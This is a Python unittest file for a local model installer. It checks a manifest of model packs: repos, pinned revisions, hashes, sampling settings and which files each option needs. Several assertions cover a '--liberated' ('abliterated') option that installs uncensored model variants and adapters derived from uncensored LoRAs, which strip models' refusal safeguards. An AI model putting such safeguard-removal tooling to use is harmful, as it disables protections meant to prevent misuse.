"""the installer, without the network: the manifest's checks, a GGUF's split stamp read, written and hashed as
published, the user's files found (by bytes, then SHA-256 - their names free), a pack laid out from them.

    python3 -m unittest tools/install/test_install.py
"""
import argparse
import hashlib
import json
import math
import os
import random
import shutil
import struct
import subprocess
import sys
import tarfile
import tempfile
import unittest
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import doctor  # noqa: E402
import fetch  # noqa: E402
import layout  # noqa: E402
import adapter_lora  # noqa: E402
import adapter_mg  # noqa: E402
import overlay_q4x  # noqa: E402
import osmos_install  # noqa: E402
import manifest  # noqa: E402
import host  # noqa: E402
import rig  # noqa: E402
import stamp  # noqa: E402
import userfiles  # noqa: E402
import versions  # noqa: E402

REAL = os.path.join(os.path.dirname(os.path.abspath(__file__)), "packs.json")
REV = "2688c0c3c2c3b052ec4f6d10a8417b0ef7ee4eba"


def gguf(path, no, count, payload):
    """a GGUF v3 of no tensors: split.no (no - 1) and split.count, uint16 each as unsloth's are, then `payload`"""
    def s(t):
        b = t.encode()
        return struct.pack("<Q", len(b)) + b
    head = b"GGUF" + struct.pack("<IQQ", 3, 0, 2)
    head += s("split.no") + struct.pack("<IH", 2, no - 1) + s("split.count") + struct.pack("<IH", 2, count)
    with open(path, "wb") as f:
        f.write(head + payload)


def sha(path):
    with open(path, "rb") as f:
        return hashlib.sha256(f.read()).hexdigest()


def put(path, data):
    with open(path, "wb") as f:
        f.write(data)


def entry(path, repo="r/a", revision=REV, **kw):
    e = {"repo": repo, "revision": revision, "path": "dir/" + os.path.basename(path), "bytes": os.path.getsize(path),
         "sha256": sha(path)}
    e.update(kw)
    return e


RIG_PIN = {"repo": "me/rig", "version": "v1.0.0", "install_sha256": "0" * 64}
ROW = {"id": "t", "max_tokens": 4096, "reserve": 4096, "efforts": ["low", "high"], "effort": "high", "aliases": ["t"]}


class Manifest(unittest.TestCase):
    def test_real(self):
        m = manifest.load(REAL)
        self.assertRegex(m["rig"]["version"], r"^v[0-9]+\.[0-9]+\.[0-9]+$")
        self.assertEqual(set(m["packs"]), {"osmos-evo-1214", "osmos-evo-1214-s", "ud-iq1_m-1214", "ud-q2_k_xl-1214",
                                           "osmos-evo-inkling", "osmos1.7b-q8", "osmos1.7b-q4",
                                           "inkling-2-mini", "inkling-2-mini-liberated",
                                           "inkling-2-mini-liberated-s", "minicpm5", "qwen4-35b-a3b-q4",
                                           "qwen4-35b-a3b-fp8", "qwen4-35b-a3b-gsq-iq3xxs", "osmos35b",
                                           "nemochonk-nano", "nemochonk-nano-liberated", "nemochonk-nano-liberated-q1",
                                           "nemochonk-flash", "muse-glimmer-1.5", "hy4.1-flash"})
        self.assertEqual(set(m.get("deprecated", {})), {
            "hy4-flash", "osmos-evo-hy4",
            "osmos-evo-1017", "osmos-evo-a", "osmos-evo-1017-fast", "ud-iq1_s", "ud-iq1_m", "ud-iq2_xxs",
            "gsq-rco-coder", "gsq-rco-coder-uncensored",
            "qwen38-ud-iq3_xxs", "qwen38-ud-q4_k_xl",
        })
        for nid in ("npu-ds", "npu-lfm3"):
            self.assertEqual(m["files"][nid]["release"], "v0.21.0", nid)
        o17_settings = {"max_context": 524288, "max_tokens": 4096, "preserve_thinking": True, "temperature": 0.1,
                        "top_k": 50}  # 0.31.1: v-r20+EI2+RL1, 512K LSA, Q4_0-QAT DFlash2 drafter
        # 0.31.1: the old pack (and 0.11.1's vibes1.7b) upgrade to its Q8_0 line, its rig row's names moved with it
        q8_aliases = ["osmos-1.7b-q8", "osmos1.7b", "vibes1.7b", "vibes"]
        for pid, shard, npu, aliases in (("osmos1.7b-q8", "osmos1.7b-q8_0", "npu-lfm3", q8_aliases),
                                         ("osmos1.7b-q4", "osmos1.7b-q4_0", None, ["osmos-1.7b-q4"])):
            v = m["packs"][pid]
            self.assertEqual((v["shards"], v["drafter"], v["drafter_kind"], v["lsa"], v["npu"]),
                             ([shard], ["osmos1.7b-dflash2-q4"], "dflash2", "osmos1.7b-lsa", npu), pid)
            self.assertEqual(v["settings"], o17_settings, pid)
            self.assertEqual((v["rig"]["efforts"], v["rig"]["effort"], v["rig"]["aliases"]),
                             (["none", "high"], "high", aliases), pid)
            self.assertEqual({m["files"][f]["repo"] for f in v["shards"] + v["drafter"] + [v["lsa"]]},
                             {"mrsirg97-rgb/osmos1.7b"}, pid)
        self.assertEqual((manifest.pack_id(m, "osmos1.7b"), manifest.pack_id(m, "vibes1.7b")),
                         ("osmos1.7b-q8", "osmos1.7b-q8"))
        mini_settings = {"max_context": 1048576, "max_tokens": 4096, "kv_q8": True, "temperature": 1.0,
                         "int8": False}  # 0.14.0: temp 1.0; 0.18.0: f16 at decode (DESIGN.md)
        self.assertEqual(m["packs"]["inkling-2-mini"]["settings"], mini_settings)
        for pid, shards, alias in (("inkling-2-mini-liberated", ["ink2-mini-lib-1", "ink2-mini-lib-2"], "mini-lib"),
                                   ("inkling-2-mini-liberated-s", ["ink2-mini-lib-s"], "mini-lib-s")):
            lp = m["packs"][pid]  # 0.20.1: liberated Inkling-2-Mini (s3bo2a10), native NVFP4/MXFP8 and Q2_0-hybrid
            self.assertEqual((lp["shards"], lp["drafter"], lp["drafter_kind"], lp["table"], lp["overlay"]),
                             (shards, ["ink2-mini-mtp"], "mtp", None, None), pid)
            self.assertEqual(lp["settings"], mini_settings, pid)
            self.assertEqual((lp["rig"]["aliases"], lp["rig"]["efforts"], lp["rig"]["effort"]),
                             ([alias], ["low", "high", "max"], "high"), pid)
            self.assertEqual({m["files"][f]["repo"] for f in lp["shards"]},
                             {"mrsirg97-rgb/inkling-2-mini-liberated-s3bo2a10"}, pid)
        # 0.15.2: each pack's sampling what measured best here (DESIGN.md, "0.15.2"): its release's (cards,
        # generation_config.json) where greedy looped on the stuck session's replay - Mini and Small (entered it),
        # DeepSeek (kept it); greedy where it did not and drafts faster - Qwen, Hy4-flash; osmos1.7b its card's (free:
        # no drafter). Inkling-2-Small's states none: Mini's 1.0, its family's
        release = {"osmos-evo-1214": (1.0, 1.0, None), "osmos-evo-1214-s": (1.0, 1.0, None), "ud-iq1_m-1214": (1.0, 1.0, None), "ud-q2_k_xl-1214": (1.0, 1.0, None),
                   "osmos-evo-inkling": (1.0, None, None),
                   "osmos1.7b-q8": (0.1, None, 50), "osmos1.7b-q4": (0.1, None, 50),
                   "inkling-2-mini": (1.0, None, None),
                   "inkling-2-mini-liberated": (1.0, None, None), "inkling-2-mini-liberated-s": (1.0, None, None),
                   "minicpm5": (1.0, 0.95, None),  # (0.23.0: its card's thinking mode - the pack thinks by default)
                   "qwen4-35b-a3b-q4": (1.0, 0.95, 20),  # (0.24.0; 0.25.1: renamed -q4, streamed BF16 Engram, inline MTP)
                   "qwen4-35b-a3b-fp8": (1.0, 0.95, 20),  # (0.25.1: lossless FP8_128 + BF16 + streamed BF16 Engram)
                   "qwen4-35b-a3b-gsq-iq3xxs": (1.0, 0.95, 20),  # (ISTA-DASLab's GSQ-RCO: Qwen4's card's sampling)
                   "osmos35b": (1.0, 0.95, 20),  # (0.29.2: Q2_0-QAT-Q8_0 post-trained Qwen4-35B-A3B, Qwen4's sampling)
                   "nemochonk-nano": (1.0, 1.0, None),  # (0.32.0: Mistral 5 NemoChonk-Nano-95B, T=1.0, top_p=1.0, min_p=0.005)
                   "nemochonk-nano-liberated": (1.0, 1.0, None),  # (0.35.0: Liberated NemoChonk-Nano-95B lossless MXFP4)
                   "nemochonk-nano-liberated-q1": (1.0, 1.0, None),  # (0.35.0: Liberated QAT IQ1_M + native Q4_0 KV)
                   "nemochonk-flash": (1.0, 1.0, None),  # (0.32.1: Mistral 5 NemoChonk-Flash-422B, T=1.0, top_p=1.0, min_p=0.005)
                   "muse-glimmer-1.5": (1.0, 0.95, 64),  # (0.33.0: Meta Muse-Glimmer-1.5-30B, T=1.0, top_p=0.95, top_k=64)
                   "hy4.1-flash": (0.9, 1.0, None)}  # (0.38.0: Tencent Hy4.1-flash lossless INT4, generation_config T=0.9, top_p=1.0)
        for pid, (t, p, k) in release.items():
            st = m["packs"][pid]["settings"]
            self.assertEqual((st.get("temperature"), st.get("top_p"), st.get("top_k")), (t, p, k), pid)
        self.assertEqual(set(release), set(m["packs"]))  # (a new pack: its release's sampling named here)
        for pid, quant in (("minicpm5", "Q8_0"),):  # 0.23.0: OpenBMB's own GGUF (Q8_0 alone: its Q4_K_M not shipped)
            c = m["packs"][pid]
            self.assertEqual({(m["files"][f]["repo"], m["files"][f]["path"]) for f in c["shards"]},
                             {("openbmb/MiniCPM5-15B-A2.5B-GGUF", f"MiniCPM5-15B-A2.5B-{quant}.gguf")}, pid)
            self.assertEqual((c["drafter"], c["drafter_kind"], c["table"], c["picks"], c["overlay"]),
                             (["minicpm5-dspark"], "dflash", None, None, None), pid)  # DSpark: one GGUF
            self.assertEqual(c["settings"], {"max_context": 524288, "max_tokens": 4096, "temperature": 1.0,
                                             "top_p": 0.95}, pid)  # its native 512K (the operator's default)
            self.assertEqual((c["rig"]["efforts"], c["rig"]["effort"]), (["none", "high"], "high"), pid)  # on / off
        self.assertEqual((m["files"]["minicpm5-dspark"]["repo"], m["files"]["minicpm5-dspark"]["path"]),
                         ("openbmb/MiniCPM5-15B-A2.5B-DSpark-GGUF", "MiniCPM5-15B-A2.5B-DSpark.gguf"))
        q4_settings = {"max_context": 1048576, "max_tokens": 4096, "stream_ngram": True,
                       "preserve_thinking": True, "temperature": 1.0, "top_p": 0.95, "top_k": 20}
        q4 = m["packs"]["qwen4-35b-a3b-q4"]  # 0.24.0; 0.25.1: renamed -q4, UD-Q4_K_M + streamed BF16 Engram + inline MTP
        self.assertEqual((q4["shards"], q4["engram"], q4["table"], q4["drafter"], q4["drafter_kind"], q4["overlay"]),
                         (["qwen4-35b-q4km-1"], "qwen4-35b-engram-bf16", None, [], "inline", None))
        self.assertEqual(q4["settings"], q4_settings)
        self.assertEqual((q4["rig"]["efforts"], q4["rig"]["effort"], q4["rig"]["aliases"]),
                         (["none", "low", "high", "xhigh"], "high", ["qwen4-s", "qwen4-q4", "qwen4-35b-a3b"]))
        self.assertEqual({m["files"][f]["repo"] for f in q4["shards"] + [q4["engram"]]},
                         {"unsloth/Qwen4-35B-A3B-GGUF"})
        self.assertEqual(manifest.pack_id(m, "qwen4-35b-a3b"), "qwen4-35b-a3b-q4")
        q4f = m["packs"]["qwen4-35b-a3b-fp8"]  # 0.25.1: lossless FP8_128 + BF16 + streamed lossless BF16 Engram; 0.28.1: kl2 overlay
        self.assertEqual((q4f["shards"], q4f["engram"], q4f["table"], q4f["drafter"], q4f["drafter_kind"], q4f["overlay"]),
                         (["qwen4-35b-fp8"], "qwen4-35b-engram-bf16", None, [], "inline", "qwen4-35b-fp8-lib-kl2"))
        self.assertEqual(q4f["settings"], q4_settings)
        self.assertEqual((q4f["rig"]["efforts"], q4f["rig"]["effort"], q4f["rig"]["aliases"]),
                         (["none", "low", "high", "xhigh"], "high", ["qwen4", "qwen4-fp8"]))
        self.assertEqual(m["files"]["qwen4-35b-fp8"]["repo"], "mrsirg97-rgb/Qwen4-35B-A3B-FP8-GGUF")
        self.assertEqual(m["files"]["qwen4-35b-fp8-lib-kl2"]["repo"], "mrsirg97-rgb/Qwen4-35B-A3B-FP8-liberated-kl2")
        self.assertEqual(m["files"][q4f["engram"]]["repo"], "unsloth/Qwen4-35B-A3B-GGUF")
        self.assertTrue(osmos_install.parser().parse_args(["qwen4-35b-a3b-fp8", "--liberated"]).abliterated)
        # the vision encoder's projectors (src/vision), pinned beside the packs they serve: unsloth's mmproj-BF16.gguf,
        # each Qwen4 pack's (laid out with --vision)
        f = m["files"]["qwen4-35b-mmproj-bf16"]
        self.assertEqual((f["repo"], f["path"], f["bytes"]), ("unsloth/Qwen4-35B-A3B-GGUF", "mmproj-BF16.gguf", 902822144))
        self.assertEqual({pid: (p["mmproj"], p.get("vision_tokens")) for pid, p in m["packs"].items() if p.get("mmproj")},
                         {"qwen4-35b-a3b-q4": ("qwen4-35b-mmproj-bf16", 4096),
                          "qwen4-35b-a3b-fp8": ("qwen4-35b-mmproj-bf16", 4096),
                          "qwen4-35b-a3b-gsq-iq3xxs": ("qwen4-35b-mmproj-bf16", 4096),
                          "osmos35b": ("qwen4-35b-mmproj-bf16", 4096),
                          "nemochonk-nano": ("m5-nano-mmproj-bf16", 3025),
                          "nemochonk-nano-liberated": ("m5-nano-lib-mmproj-bf16", 3025),
                          "nemochonk-nano-liberated-q1": ("m5-nano-lib-mmproj-bf16", 3025),
                          "nemochonk-flash": ("m5-flash-mmproj-bf16", 3025),
                          "muse-glimmer-1.5": ("muse-glimmer-1.5-mmproj", 4096)})
        gsq = m["packs"]["qwen4-35b-a3b-gsq-iq3xxs"]  # ISTA-DASLab's GSQ-RCO IQ3_XXS: IQ1_M .. IQ3_S experts, the same Engram
        self.assertEqual((gsq["shards"], gsq["gpu_gib"], gsq["engram"], gsq["table"], gsq["drafter"], gsq["drafter_kind"], gsq["overlay"]),
                         (["qwen4-35b-gsq-iq3xxs-1"], 22, "qwen4-35b-engram-bf16", None, [], "inline", None))
        self.assertEqual(gsq["settings"], q4_settings)
        self.assertEqual((gsq["rig"]["efforts"], gsq["rig"]["effort"], gsq["rig"]["aliases"]),
                         (["none", "low", "high", "xhigh"], "high", ["qwen4-gsq", "qwen4-iq3xxs"]))
        # the DFlash2 block drafter (opt-in, --dflash2): unsloth's Q8_0 GGUF of RadixArk's checkpoint (its selector's
        # codebooks Q8_0: the Q4_K_M's are Q4_K), on each Qwen4 pack beside the default inline MTP head
        df = m["files"]["qwen4-35b-dflash2-q8"]
        self.assertEqual((df["repo"], df["revision"], df["path"], df["bytes"], df["sha256"]),
                         ("unsloth/Qwen4-35B-A3B-GGUF", "3260a77d6f04ad2a5b227b1915b6a1d148140fad",
                          "MTP/dflash-Qwen4-35B-A3B-Q8_0.gguf", 431124544,
                          "641fb7844ce537112ac48b6a73d24dc5069eddb206e8a4f9e2fe21511640546c"))
        # its file records no target_feature; the checkpoint was trained on the hc-mixed input: the packs state it
        self.assertEqual({pid: (p["dflash2"], p["drafter_kind"], p.get("dflash2_feature"))
                          for pid, p in m["packs"].items() if p.get("dflash2")},
                         {pid: ("qwen4-35b-dflash2-q8", "inline", "hc_mixed") for pid in
                          ("qwen4-35b-a3b-q4", "qwen4-35b-a3b-fp8", "qwen4-35b-a3b-gsq-iq3xxs", "osmos35b")})
        self.assertNotIn("qwen4-35b-dflash2-q8", osmos_install.needed(m, ["qwen4-35b-a3b-gsq-iq3xxs"], False))
        self.assertEqual(osmos_install.needed(m, ["qwen4-35b-a3b-gsq-iq3xxs"], False, dflash2=True)[-1],
                         "qwen4-35b-dflash2-q8")
        self.assertTrue(osmos_install.parser().parse_args(["qwen4-35b-a3b-gsq-iq3xxs", "--dflash2"]).dflash2)
        o35 = m["packs"]["osmos35b"]  # 0.29.2: Q2_0-QAT-Q8_0 (34L Q2_0 QAT + 6L FP8_128 + Q8_0 dense) + BF16 Engram
        self.assertEqual((o35["shards"], o35["gpu_gib"], o35["engram"], o35["table"], o35["drafter"],
                          o35["drafter_kind"], o35["overlay"]),
                         (["osmos35b-q2_0-qat-q8_0"], 25, "qwen4-35b-engram-bf16", None, [], "inline", None))
        self.assertEqual(o35["settings"], q4_settings)
        self.assertEqual((o35["rig"]["efforts"], o35["rig"]["effort"], o35["rig"]["aliases"]),
                         (["none", "low", "high", "xhigh"], "high", ["osmos-35b", "osmos35b-q2"]))
        o35f = m["files"]["osmos35b-q2_0-qat-q8_0"]
        self.assertEqual((o35f["repo"], o35f["revision"], o35f["path"], o35f["bytes"], o35f["sha256"]),
                         ("mrsirg97-rgb/osmos35b-GGUF", "c243c954fd22842cd63ce2ee8a3eb51773fc77e5",
                          "osmos35b-Q2_0-QAT-Q8_0.gguf", 16588982688,
                          "2e2d96f4d6cd6ecd0e9a222da7f87444c830c02d029f2bc7f9066e14ea45f918"))
        self.assertEqual(osmos_install.needed(m, ["osmos35b"], False),
                         ["osmos35b-q2_0-qat-q8_0", "qwen4-35b-engram-bf16"])
        self.assertEqual(osmos_install.needed(m, ["osmos35b"], False, dflash2=True)[-1], "qwen4-35b-dflash2-q8")
        self.assertIn("qwen4-35b-mmproj-bf16", osmos_install.needed(m, ["osmos35b"], False, vision=True))
        m5 = m["packs"]["nemochonk-nano"]  # 0.32.0: Mistral 5 NemoChonk-Nano-95B lossless + opt-in Q8_0 overlay & Pixtral 30L
        self.assertEqual((m5["shards"], m5["gpu_gib"], m5["table"], m5["drafter"], m5["drafter_kind"], m5["overlay"],
                          m5.get("dense_q5k"), m5["dense_q8"], m5["mmproj"]),
                         (["m5-nano-1", "m5-nano-2", "m5-nano-3", "m5-nano-4"], 22, None, [], "inline", None,
                          None, "m5-nano-dense-q8", "m5-nano-mmproj-bf16"))
        self.assertEqual(m5["settings"], {"max_context": 1048576, "max_tokens": 4096, "temperature": 1.0, "top_p": 1.0,
                                          "min_p": 0.005})
        self.assertEqual((m5["rig"]["efforts"], m5["rig"]["effort"], m5["rig"]["aliases"]),
                         (["none", "low", "high", "max"], "high", ["nemochonk", "m5-nano", "mistral5-nano"]))
        self.assertEqual({m["files"][f]["repo"] for f in m5["shards"] + [m5["dense_q8"], m5["mmproj"]]},
                         {"mrsirg97-rgb/NemoChonk-Nano-95B-A7B-Preview-GGUF"})
        self.assertEqual(osmos_install.needed(m, ["nemochonk-nano"], False),
                         ["m5-nano-1", "m5-nano-2", "m5-nano-3", "m5-nano-4"])
        self.assertEqual(osmos_install.needed(m, ["nemochonk-nano"], False, q8_dense=True),
                         ["m5-nano-1", "m5-nano-2", "m5-nano-3", "m5-nano-4", "m5-nano-dense-q8"])
        self.assertEqual(osmos_install.needed(m, ["nemochonk-nano"], False, q8_dense=True, vision=True),
                         ["m5-nano-1", "m5-nano-2", "m5-nano-3", "m5-nano-4", "m5-nano-dense-q8", "m5-nano-mmproj-bf16"])
        m5l = m["packs"]["nemochonk-nano-liberated"]  # 0.35.0: Liberated NemoChonk-Nano-95B lossless + Q5_K/Q8_0 & Pixtral 30L
        self.assertEqual((m5l["shards"], m5l["gpu_gib"], m5l["table"], m5l["drafter"], m5l["drafter_kind"], m5l["overlay"],
                          m5l["dense_q5k"], m5l["dense_q8"], m5l["mmproj"]),
                         ([f"m5-nano-lib-{i}" for i in range(1, 5)], 22, None, [], "inline", None,
                          "m5-nano-lib-dense-q5k", "m5-nano-lib-dense-q8", "m5-nano-lib-mmproj-bf16"))
        self.assertEqual(m5l["settings"], m5["settings"])
        self.assertEqual({m["files"][f]["repo"] for f in m5l["shards"] + [m5l["dense_q5k"], m5l["dense_q8"], m5l["mmproj"]]},
                         {"mrsirg97-rgb/NemoChonk-Nano-95B-A7B-Preview-liberated-GGUF"})
        self.assertEqual({m["files"][f]["revision"] for f in m5l["shards"] + [m5l["dense_q5k"], m5l["dense_q8"], m5l["mmproj"]]},
                         {"a784da183b323d4c7418acaf1e8aa9de38cbb5dc"})
        m5q = m["packs"]["nemochonk-nano-liberated-q1"]  # 0.35.0: Liberated QAT IQ1_M + native Q4_0 KV + Q5_K/Q8_0 & Pixtral 30L
        self.assertEqual((m5q["shards"], m5q["gpu_gib"], m5q["table"], m5q["drafter"], m5q["drafter_kind"], m5q["overlay"],
                          m5q["dense_q5k"], m5q["dense_q8"], m5q["mmproj"]),
                         (["m5-nano-lib-q1-1", "m5-nano-lib-q1-2"], 22, None, [], "inline", None,
                          "m5-nano-lib-q1-dense-q5k", "m5-nano-lib-q1-dense-q8", "m5-nano-lib-mmproj-bf16"))
        self.assertEqual(m5q["settings"], dict(m5["settings"], kv_q4=True))
        self.assertEqual(osmos_install.needed(m, ["nemochonk-nano-liberated-q1"], False, q5k_dense=True),
                         ["m5-nano-lib-q1-1", "m5-nano-lib-q1-2", "m5-nano-lib-q1-dense-q5k"])
        m5f = m["packs"]["nemochonk-flash"]  # 0.32.1: Mistral 5 NemoChonk-Flash-422B lossless + picks + Q5_K/Q8_0 & Pixtral 30L
        self.assertEqual((m5f["shards"], m5f["gpu_gib"], m5f["table"], m5f["picks"], m5f["drafter"], m5f["drafter_kind"],
                          m5f["overlay"], m5f["dense_q5k"], m5f["dense_q8"], m5f["mmproj"]),
                         ([f"m5-flash-{i}" for i in range(1, 9)], 59, None, "picks-m5-flash", [], "inline", None,
                          "m5-flash-dense-q5k", "m5-flash-dense-q8", "m5-flash-mmproj-bf16"))
        self.assertEqual(m5f["settings"], m5["settings"])
        self.assertEqual((m5f["rig"]["efforts"], m5f["rig"]["effort"], m5f["rig"]["aliases"]),
                         (["none", "low", "high", "max"], "high", ["m5-flash", "mistral5-flash", "flash-422b"]))
        self.assertEqual({m["files"][f]["repo"] for f in m5f["shards"] + [m5f["picks"], m5f["dense_q5k"], m5f["dense_q8"], m5f["mmproj"]]},
                         {"mrsirg97-rgb/NemoChonk-Flash-422B-A24B-Preview-GGUF"})
        self.assertEqual({m["files"][f]["revision"] for f in m5f["shards"] + [m5f["picks"], m5f["dense_q5k"], m5f["dense_q8"], m5f["mmproj"]]},
                         {"88b7cf69838dbc018f4543741d91be98336e045a"})
        self.assertEqual(osmos_install.needed(m, ["nemochonk-flash"], False),
                         [f"m5-flash-{i}" for i in range(1, 9)] + ["picks-m5-flash"])
        self.assertEqual(osmos_install.needed(m, ["nemochonk-flash"], False, q5k_dense=True, vision=True),
                         [f"m5-flash-{i}" for i in range(1, 9)] + ["picks-m5-flash", "m5-flash-dense-q5k", "m5-flash-mmproj-bf16"])
        mg = m["packs"]["muse-glimmer-1.5"]  # 0.33.0: Meta Muse-Glimmer-1.5-30B INT4-QAT + DFlash-2 (B=16) & ViT-G/14
        self.assertEqual((mg["shards"], mg["gpu_gib"], mg["table"], mg["picks"], mg["drafter"], mg["drafter_kind"],
                          mg["overlay"], mg["mmproj"], mg.get("vision_tokens")),
                         (["muse-glimmer-1.5-q4k"], 25, None, None, ["muse-glimmer-1.5-dflash2"], "dflash2", None,
                          "muse-glimmer-1.5-mmproj", 4096))
        lib = m["files"][mg["adapter"]]  # --liberated: AtomicChat's direction, an adapter made here of its LoRA
        self.assertEqual(lib["derive"], {"with": "adapter_mg", "lora": "muse-glimmer-1.5-lora",
                                         "model": "muse-glimmer-1.5-q4k", "strength": 1.1})
        self.assertEqual(m["files"]["muse-glimmer-1.5-lora"]["repo"], "AtomicChat/Muse-Glimmer-1.5-30B-Uncensored-GGUF")
        self.assertEqual(osmos_install.needed(m, ["muse-glimmer-1.5"], True),
                         ["muse-glimmer-1.5-q4k", "muse-glimmer-1.5-dflash2", "muse-glimmer-1.5-lora"])
        self.assertNotIn("muse-glimmer-1.5-lora", osmos_install.needed(m, ["muse-glimmer-1.5"], False))
        self.assertEqual(mg["settings"], {"max_context": 1048576, "max_tokens": 4096, "temperature": 1.0,
                                          "top_p": 0.95, "top_k": 64, "reasoning_effort": "high"})
        self.assertEqual((mg["rig"]["efforts"], mg["rig"]["effort"], mg["rig"]["aliases"]),
                         (["low", "medium", "high", "xhigh"], "high", ["muse", "muse-glimmer", "glimmer"]))
        self.assertEqual({m["files"][f]["repo"] for f in mg["shards"] + mg["drafter"] + [mg["mmproj"]]},
                         {"meta-models/Muse-Glimmer-1.5-30B-GGUF"})
        self.assertEqual({m["files"][f]["revision"] for f in mg["shards"] + mg["drafter"] + [mg["mmproj"]]},
                         {"916bf4e6737f6e99751310a7d4c569f21da516aa"})
        self.assertEqual(osmos_install.needed(m, ["muse-glimmer-1.5"], False),
                         ["muse-glimmer-1.5-q4k", "muse-glimmer-1.5-dflash2"])
        self.assertEqual(osmos_install.needed(m, ["muse-glimmer-1.5"], False, vision=True),
                         ["muse-glimmer-1.5-q4k", "muse-glimmer-1.5-dflash2", "muse-glimmer-1.5-mmproj"])
        g1 = m["files"]["qwen4-35b-gsq-iq3xxs-1"]
        self.assertEqual((g1["repo"], g1["revision"], g1["sha256"]), ("ISTA-DASLab/Qwen4-35B-A3B-GSQ-RCO-GGUF",
                         "5ad37d0645bfce69cab202c1077fad1243e25bed",
                         "6c9edd5ee7913f23bb57160408b0f9c7acf9d92354b84dcaba7bdbc0a0e5b033"))
        self.assertNotIn("osmos-evo", m.get("aliases", {}))  # 0.30.0: removed (1017 & 1214 are distinct models)
        self.assertNotIn("osmos-evo-a", m.get("aliases", {}))  # 0.34.3: 1017 deprecated
        e12 = m["packs"]["osmos-evo-1214"]  # 0.30.0/0.30.3: DeepSeek-V4.1-Flash-1214 (external --engram, zero stamping)
        self.assertEqual((e12["shards"], e12["gpu_gib"], e12["table"], e12["engram"], e12["picks"], e12["drafter"],
                          e12["overlay"], e12["npu"]),
                         (["evo-1214-1", "evo-1214-2", "evo-1214-3", "evo-1214-4", "evo-1214-5"], 28,
                          None, "engram-1214-mxfp8", "picks-evo-1214",
                          ["drafter-1214-bin", "drafter-1214-json"], None, "npu-ds"))
        self.assertEqual(e12["settings"], {"no_guess": True, "max_context": 1048576, "max_tokens": 4096,
                                           "temperature": 1.0, "top_p": 1.0})
        self.assertEqual((e12["rig"]["id"], e12["rig"]["efforts"], e12["rig"]["effort"], e12["rig"]["aliases"]),
                         ("deepseek-1214-evo", ["low", "high", "max"], "max", ["ds-evo-1214", "ds1214"]))
        s12 = m["packs"]["osmos-evo-1214-s"]  # 0.30.0/0.30.3: Strix Halo 128 GB edition (external --engram)
        self.assertEqual((s12["shards"], s12["gpu_gib"], s12["table"], s12["engram"], s12["picks"], s12["drafter"],
                          s12["overlay"], s12["adapter"], s12["npu"]),
                         (["evo-1214-s-1", "evo-1214-s-2", "evo-1214-s-3", "evo-1214-s-4"], 26,
                          None, "engram-1214-mxfp8", "picks-evo-1214-s",
                          ["drafter-1214-bin", "drafter-1214-json"], None, "ds1214-liberated", "npu-ds"))
        # 0.37.0: DeepSeek-1214 --liberated is a 20.8 KB runtime adapter (derived from AtomicChat's LoRA) on all 4 packs
        # and composes cleanly alongside --q5k-dense
        ds_lib = m["files"]["ds1214-liberated"]
        self.assertEqual(ds_lib["derive"], {"with": "adapter_lora", "lora": "ds1214-lora", "strength": 1.2})
        self.assertEqual(m["files"]["ds1214-lora"]["repo"],
                         "AtomicChat/DeepSeek-V4.1-Flash-1214-Uncensored-GSQ-RCO-GGUF")
        self.assertEqual([f for f in osmos_install.needed(m, ["osmos-evo-1214-s"], True, q5k_dense=True)
                          if f in ("ds1214-lora", "evo-1214-dense-q5k")], ["ds1214-lora", "evo-1214-dense-q5k"])
        osmos_install.q5k_dense_ask(m, osmos_install.parser().parse_args(
            ["osmos-evo-1214-s", "--liberated", "--q5k-dense"]))
        self.assertEqual(s12["settings"], e12["settings"])
        self.assertEqual((s12["rig"]["id"], s12["rig"]["efforts"], s12["rig"]["effort"], s12["rig"]["aliases"]),
                         ("deepseek-1214-evo-s", e12["rig"]["efforts"], e12["rig"]["effort"],
                          ["ds-evo-1214-s", "ds1214-s"]))
        u12 = m["packs"]["ud-iq1_m-1214"]  # 0.30.2/0.30.3: Unsloth 1214 UD-IQ1_M (external --engram)
        self.assertEqual((u12["shards"], u12["gpu_gib"], u12["table"], u12["engram"], u12["picks"], u12["drafter"],
                          u12["overlay"], u12["npu"]),
                         (["ud-iq1_m-1214-1", "ud-iq1_m-1214-2", "ud-iq1_m-1214-3", "ud-iq1_m-1214-4"], 28,
                          None, "engram-1214-mxfp8", "picks-evo-1214",
                          ["drafter-1214-bin", "drafter-1214-json"], None, "npu-ds"))
        self.assertEqual(u12["settings"], e12["settings"])
        self.assertEqual((u12["rig"]["id"], u12["rig"]["efforts"], u12["rig"]["effort"], u12["rig"]["aliases"]),
                         ("deepseek-1214-ud-m", e12["rig"]["efforts"], e12["rig"]["effort"],
                          ["ds1214-m", "ds1214-ud-m"]))
        q12 = m["packs"]["ud-q2_k_xl-1214"]  # 0.31.2: Unsloth 1214 UD-Q2_K_XL (6 weight shards + external --engram, guess ON)
        self.assertEqual((q12["shards"], q12["gpu_gib"], q12["table"], q12["engram"], q12["picks"], q12["drafter"],
                          q12["overlay"], q12["npu"]),
                         ([f"ud-q2_k_xl-1214-{i}" for i in range(1, 7)], 31,
                          None, "engram-1214-mxfp8", "picks-evo-1214",
                          ["drafter-1214-bin", "drafter-1214-json"], None, "npu-ds"))
        self.assertEqual(q12["settings"], dict(e12["settings"], no_guess=False))
        self.assertEqual((q12["rig"]["id"], q12["rig"]["efforts"], q12["rig"]["effort"], q12["rig"]["aliases"]),
                         ("deepseek-1214-ud-q2", e12["rig"]["efforts"], e12["rig"]["effort"],
                          ["ds1214-q2", "ds1214-ud-q2"]))
        for pid in ("osmos-evo-1214", "osmos-evo-1214-s", "ud-iq1_m-1214", "ud-q2_k_xl-1214"):  # 0.30.2/0.31.2/0.37.0: shared Q5_K dense & runtime liberation adapter
            self.assertEqual(m["packs"][pid]["dense_q5k"], "evo-1214-dense-q5k", pid)
            self.assertEqual(m["packs"][pid]["adapter"], "ds1214-liberated", pid)
        self.assertNotIn("engram-iq4_nl", m["files"])  # one Engram for every DeepSeek pack: none of its own
        self.assertEqual(osmos_install.needed(m, ["osmos-evo-1214", "osmos-evo-1214-s", "ud-iq1_m-1214"],
                                              False).count("engram-1214-mxfp8"), 1)  # fetched once for them all
        self.assertEqual(m["files"]["engram-1214-mxfp8"]["stamp"], [6, 6])
        hy41 = m["packs"]["hy4.1-flash"]  # 0.38.0: Tencent Hy4.1-flash lossless INT4 + osmos-picks.bin + DFly2.1 drafter
        self.assertEqual((hy41["shards"], hy41["gpu_gib"], hy41["table"], hy41["picks"], hy41["drafter"],
                          hy41["drafter_kind"], hy41["overlay"]),
                         (["hy4.1-int4-1", "hy4.1-int4-2"], 26, None, "hy4.1-int4-picks", ["hy4.1-dfly2.1"], "dfly", None))
